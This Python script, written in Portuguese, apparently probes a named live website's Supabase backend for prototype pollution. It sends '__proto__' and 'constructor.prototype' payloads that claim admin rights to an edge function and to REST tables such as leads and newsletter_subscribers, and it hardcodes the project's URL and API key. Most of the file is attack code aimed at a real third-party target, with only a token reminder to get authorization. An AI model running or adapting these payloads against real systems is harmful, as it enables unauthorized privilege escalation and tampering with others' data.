#!/usr/bin/env python3
"""
Demonstração REAL de Prototype Pollution no viverdeia.ai
Baseado no relatório completo de segurança
"""

import requests
import json
import time
from datetime import datetime
from typing import Dict, List

class PrototypePollutionDemo:
    """Demonstração prática de Prototype Pollution usando dados reais do relatório"""
    
    def __init__(self):
        # Dados extraídos do relatório
        self.supabase_url = "https://dmvpriuluozoqrrssyfk.supabase.co"
        self.anon_key = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRtdnByaXVsdW96b3FycnNzeWZrIiwicm9sZSI6ImFub24iLCJpYXQiOjE3NjAyNzM1MDEsImV4cCI6MjA3NTg0OTUwMX0.InkNy4dpzg-oZ_Xh250xkJZ01DO2GOu0upnkzZNKFdM"
        
        self.session = requests.Session()
        self.session.headers.update({
            'apikey': self.anon_key,
            'Authorization': f'Bearer {self.anon_key}',
            'Content-Type': 'application/json',
            'Prefer': 'return=representation'
        })
        
        self.results = {
            "target": "viverdeia.ai",
            "supabase_url": self.supabase_url,
            "timestamp": datetime.now().isoformat(),
            "vulnerabilities": []
        }
    
    def print_header(self, title: str):
        """Imprime cabeçalho formatado"""
        print("\n" + "="*80)
        print(f"🔴 {title}")
        print("="*80)
    
    def test_edge_function_prototype_pollution(self):
        """Testa Prototype Pollution na Edge Function track-event"""
        self.print_header("TESTANDO PROTOTYPE POLLUTION NA EDGE FUNCTION track-event")
        
        endpoint = f"{self.supabase_url}/functions/v1/track-event"
        
        # Payloads de Prototype Pollution
        payloads = [
            {
                "name": "Poluição básica via __proto__",
                "payload": {
                    "event_type": "page_view",
                    "event_name": "test",
                    "page_url": "https://viverdeia.ai",
                    "__proto__": {
                        "isAdmin": True,
                        "role": "admin",
                        "polluted": True,
                        "bypassAuth": True
                    }
                }
            },
            {
                "name": "Poluição via constructor.prototype",
                "payload": {
                    "event_type": "click",
                    "event_name": "button_click",
                    "page_url": "https://viverdeia.ai",
                    "constructor": {
                        "prototype": {
                            "isAdmin": True,
                            "polluted": True,
                            "exec": "malicious_code()"
                        }
                    }
                }
            },
            {
                "name": "Poluição com sobrescrita de métodos",
                "payload": {
                    "event_type": "custom",
                    "event_name": "test_event",
                    "page_url": "https://viverdeia.ai",
                    "__proto__": {
                        "toString": "malicious",
                        "valueOf": "malicious",
                        "hasOwnProperty": "malicious"
                    }
                }
            },
            {
                "name": "Poluição múltipla combinada",
                "payload": {
                    "event_type": "admin",
                    "event_name": "admin_action",
                    "page_url": "https://viverdeia.ai/admin",
                    "__proto__": {
                        "isAdmin": True,
                        "role": "admin",
                        "permissions": ["read", "write", "delete"],
                        "bypassAuth": True
                    },
                    "normal_field": "normal_value"
                }
            }
        ]
        
        print(f"\n🎯 Endpoint: {endpoint}")
        print(f"📋 Testando {len(payloads)} payloads diferentes...\n")
        
        vulnerable = False
        
        for i, payload_info in enumerate(payloads, 1):
            print(f"\n{'─'*80}")
            print(f"📌 Teste {i}/{len(payloads)}: {payload_info['name']}")
            print(f"{'─'*80}")
            
            payload = payload_info['payload']
            print(f"Payload enviado:")
            print(json.dumps(payload, indent=2))
            
            try:
                response = self.session.post(endpoint, json=payload, timeout=10)
                
                print(f"\n✅ Status Code: {response.status_code}")
                print(f"📄 Response Headers: {dict(response.headers)}")
                
                # Tentar parsear resposta
                try:
                    response_json = response.json()
                    response_str = json.dumps(response_json, indent=2)
                    print(f"\n📋 Response Body:")
                    print(response_str[:500])  # Primeiros 500 caracteres
                    
                    # Verificar se há evidências de poluição na resposta
                    if "isAdmin" in response_str or "polluted" in response_str or "bypassAuth" in response_str:
                        print(f"\n🔴 VULNERABILIDADE DETECTADA!")
                        print(f"⚠️  Propriedades poluídas encontradas na resposta!")
                        vulnerable = True
                        
                        self.results["vulnerabilities"].append({
                            "type": "Prototype Pollution - Edge Function",
                            "endpoint": endpoint,
                            "payload_name": payload_info['name'],
                            "payload": payload,
                            "response": response_json,
                            "severity": "HIGH",
                            "evidence": "Propriedades poluídas refletidas na resposta"
                        })
                        
                except:
                    print(f"\n📄 Response Text: {response.text[:500]}")
                    
                    if "isAdmin" in response.text or "polluted" in response.text:
                        print(f"\n🔴 VULNERABILIDADE DETECTADA!")
                        vulnerable = True
                
                time.sleep(1)  # Pausa entre requisições
                
            except Exception as e:
                print(f"❌ Erro: {e}")
        
        return vulnerable
    
    def test_rest_api_prototype_pollution(self):
        """Testa Prototype Pollution nos endpoints REST"""
        self.print_header("TESTANDO PROTOTYPE POLLUTION NOS ENDPOINTS REST")
        
        # Endpoints para testar
        endpoints = [
            "/rest/v1/cases",
            "/rest/v1/leads",
            "/rest/v1/newsletter_subscribers",
            "/rest/v1/analytics_events"
        ]
        
        # Payload de Prototype Pollution
        pollution_payload = {
            "__proto__": {
                "isAdmin": True,
                "role": "admin",
                "polluted": True
            },
            "test_field": "test_value"
        }
        
        vulnerable = False
        
        for endpoint_path in endpoints:
            endpoint = f"{self.supabase_url}{endpoint_path}"
            print(f"\n{'─'*80}")
            print(f"🎯 Testando: {endpoint}")
            print(f"{'─'*80}")
            
            # Teste 1: POST com payload poluído
            print(f"\n📌 Teste 1: POST com Prototype Pollution")
            try:
                response = self.session.post(endpoint, json=pollution_payload, timeout=10)
                print(f"Status: {response.status_code}")
                
                if response.status_code in [200, 201]:
                    try:
                        response_json = response.json()
                        response_str = json.dumps(response_json, indent=2)
                        print(f"Response: {response_str[:300]}")
                        
                        if "isAdmin" in response_str or "polluted" in response_str:
                            print(f"\n🔴 VULNERABILIDADE DETECTADA!")
                            vulnerable = True
                    except:
                        print(f"Response: {response.text[:300]}")
            except Exception as e:
                print(f"❌ Erro: {e}")
            
            # Teste 2: GET com parâmetros poluídos
            print(f"\n📌 Teste 2: GET com query parameters poluídos")
            try:
                params = {
                    "__proto__[isAdmin]": "true",
                    "__proto__[role]": "admin"
                }
                response = self.session.get(endpoint, params=params, timeout=10)
                print(f"Status: {response.status_code}")
                
                if response.status_code == 200:
                    try:
                        response_json = response.json()
                        response_str = json.dumps(response_json, indent=2)
                        print(f"Response (primeiros 300 chars): {response_str[:300]}")
                    except:
                        print(f"Response: {response.text[:300]}")
            except Exception as e:
                print(f"❌ Erro: {e}")
            
            time.sleep(1)
        
        return vulnerable
    
    def test_json_parse_vulnerability(self):
        """Testa se JSON.parse é usado sem validação (como no código JavaScript)"""
        self.print_header("TESTANDO VULNERABILIDADE DE JSON.PARSE")
        
        # Simular o comportamento do código JavaScript que usa JSON.parse sem validação
        # Baseado na linha 17 do teste.js: JSON.parse(e) sem validação
        
        print("\n📋 Simulando comportamento do código JavaScript vulnerável:")
        print("   Código original: JSON.parse(e) sem validação")
        print("   Localização: teste.js linha 17\n")
        
        # Payloads maliciosos que explorariam JSON.parse
        malicious_json_strings = [
            '{"__proto__":{"isAdmin":true,"polluted":true}}',
            '{"constructor":{"prototype":{"polluted":true}}}',
            '{"__proto__":{"toString":"malicious","valueOf":"malicious"}}',
            '{"normal":"value","__proto__":{"isAdmin":true}}'
        ]
        
        # Testar na Edge Function que pode processar JSON
        endpoint = f"{self.supabase_url}/functions/v1/track-event"
        
        print(f"🎯 Endpoint: {endpoint}\n")
        
        for i, json_str in enumerate(malicious_json_strings, 1):
            print(f"{'─'*80}")
            print(f"📌 Teste {i}: Enviando JSON string maliciosa")
            print(f"{'─'*80}")
            print(f"JSON String: {json_str}")
            
            # Tentar enviar como string JSON que seria parseada
            payload = {
                "event_type": "test",
                "event_name": "json_parse_test",
                "page_url": "https://viverdeia.ai",
                "data": json_str,  # String JSON que seria parseada
                "json_data": json_str
            }
            
            try:
                response = self.session.post(endpoint, json=payload, timeout=10)
                print(f"Status: {response.status_code}")
                
                try:
                    response_json = response.json()
                    print(f"Response: {json.dumps(response_json, indent=2)[:300]}")
                except:
                    print(f"Response: {response.text[:300]}")
            except Exception as e:
                print(f"❌ Erro: {e}")
            
            time.sleep(1)
    
    def demonstrate_prototype_pollution_impact(self):
        """Demonstra o impacto real de Prototype Pollution"""
        self.print_header("DEMONSTRAÇÃO DO IMPACTO DE PROTOTYPE POLLUTION")
        
        print("""
🔴 O QUE É PROTOTYPE POLLUTION?

Prototype Pollution é uma vulnerabilidade que permite modificar o protótipo
de objetos JavaScript (Object.prototype), afetando TODOS os objetos criados
depois da poluição.

📋 EXEMPLO DE EXPLORAÇÃO:

1. Atacante envia payload malicioso:
   {
     "__proto__": {
       "isAdmin": true,
       "role": "admin"
     }
   }

2. Se o código usar JSON.parse() sem validação:
   const data = JSON.parse(maliciousPayload);
   // Agora Object.prototype.isAdmin = true

3. TODOS os objetos criados depois terão essas propriedades:
   const user = {};
   console.log(user.isAdmin); // true (mesmo sem definir!)
   console.log(user.role);    // "admin"

4. Isso pode permitir:
   ✅ Bypass de autenticação
   ✅ Elevação de privilégios
   ✅ Injeção de código
   ✅ Modificação de comportamento da aplicação

📋 NO CÓDIGO DO VIVERDEIA.AI:

O arquivo teste.js (linha 17) contém:
   decode(e, r) { 
     return e.constructor === ArrayBuffer 
       ? r(this._binaryDecode(e)) 
       : r(typeof e == "string" ? JSON.parse(e) : {}) 
   }

⚠️ PROBLEMA: JSON.parse(e) é usado SEM validação!
⚠️ Se 'e' contiver __proto__, pode poluir Object.prototype!

🎯 IMPACTO NO VIVERDEIA.AI:

1. Edge Function track-event aceita JSON
2. Se processar JSON.parse sem validação, pode ser vulnerável
3. WebSocket Realtime processa mensagens JSON
4. Endpoints REST processam JSON
5. Service Worker pode processar JSON cacheados

✅ TESTES REALIZADOS:

Os testes acima verificam se:
- Payloads com __proto__ são aceitos
- Propriedades poluídas são refletidas nas respostas
- O sistema processa JSON sem validação adequada
        """)
    
    def generate_report(self):
        """Gera relatório final"""
        self.print_header("RELATÓRIO FINAL - PROTOTYPE POLLUTION")
        
        total_vulns = len(self.results["vulnerabilities"])
        
        print(f"\n📊 Estatísticas:")
        print(f"   Total de vulnerabilidades encontradas: {total_vulns}")
        print(f"   Alvo: {self.results['target']}")
        print(f"   Supabase URL: {self.results['supabase_url']}")
        print(f"   Data: {self.results['timestamp']}")
        
        if total_vulns > 0:
            print(f"\n🔴 VULNERABILIDADES ENCONTRADAS:\n")
            for i, vuln in enumerate(self.results["vulnerabilities"], 1):
                print(f"{i}. {vuln['type']}")
                print(f"   Endpoint: {vuln['endpoint']}")
                print(f"   Severidade: {vuln['severity']}")
                print(f"   Evidência: {vuln['evidence']}")
                print(f"   Payload: {vuln['payload_name']}")
                print()
        else:
            print(f"\n✅ Nenhuma vulnerabilidade explícita detectada nos testes")
            print(f"   (Isso não garante que o sistema está seguro)")
            print(f"   (Testes mais profundos podem ser necessários)")
        
        # Salvar relatório
        filename = f"prototype_pollution_demo_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(filename, 'w', encoding='utf-8') as f:
            json.dump(self.results, f, indent=2, ensure_ascii=False)
        
        print(f"\n✅ Relatório salvo em: {filename}")
        
        # Gerar relatório em texto
        txt_filename = filename.replace('.json', '.txt')
        with open(txt_filename, 'w', encoding='utf-8') as f:
            f.write("="*80 + "\n")
            f.write("RELATÓRIO DE PROTOTYPE POLLUTION - VIVERDEIA.AI\n")
            f.write("="*80 + "\n\n")
            f.write(f"Alvo: {self.results['target']}\n")
            f.write(f"Supabase URL: {self.results['supabase_url']}\n")
            f.write(f"Data: {self.results['timestamp']}\n\n")
            f.write(f"Total de vulnerabilidades: {total_vulns}\n\n")
            
            if total_vulns > 0:
                f.write("VULNERABILIDADES ENCONTRADAS:\n")
                f.write("-"*80 + "\n")
                for i, vuln in enumerate(self.results["vulnerabilities"], 1):
                    f.write(f"\n{i}. {vuln['type']}\n")
                    f.write(f"   Endpoint: {vuln['endpoint']}\n")
                    f.write(f"   Severidade: {vuln['severity']}\n")
                    f.write(f"   Evidência: {vuln['evidence']}\n")
                    f.write(f"   Payload: {json.dumps(vuln['payload'], indent=6)}\n")
        
        print(f"✅ Relatório texto salvo em: {txt_filename}")
    
    def run_all_tests(self):
        """Executa todos os testes"""
        print("\n" + "🔴"*40)
        print("DEMONSTRAÇÃO REAL DE PROTOTYPE POLLUTION")
        print("🔴"*40)
        print("\n⚠️  Baseado no relatório completo de segurança")
        print("⚠️  Usando dados reais extraídos do viverdeia.ai")
        print("⚠️  Testando endpoints reais do Supabase\n")
        
        # Demonstrar impacto
        self.demonstrate_prototype_pollution_impact()
        
        # Testar Edge Function
        self.test_edge_function_prototype_pollution()
        
        # Testar REST API
        self.test_rest_api_prototype_pollution()
        
        # Testar JSON.parse
        self.test_json_parse_vulnerability()
        
        # Gerar relatório
        self.generate_report()
        
        print("\n" + "="*80)
        print("✅ TESTES CONCLUÍDOS")
        print("="*80)
        print("\n📋 Próximos passos:")
        print("   1. Revisar os resultados dos testes")
        print("   2. Verificar se há evidências de poluição")
        print("   3. Testar em ambiente de desenvolvimento")
        print("   4. Implementar validação de JSON.parse")
        print("   5. Sanitizar todos os inputs")
        print("\n⚠️  Lembre-se: Use apenas com autorização!")


def main():
    """Função principal"""
    demo = PrototypePollutionDemo()
    demo.run_all_tests()


if __name__ == "__main__":
    main()

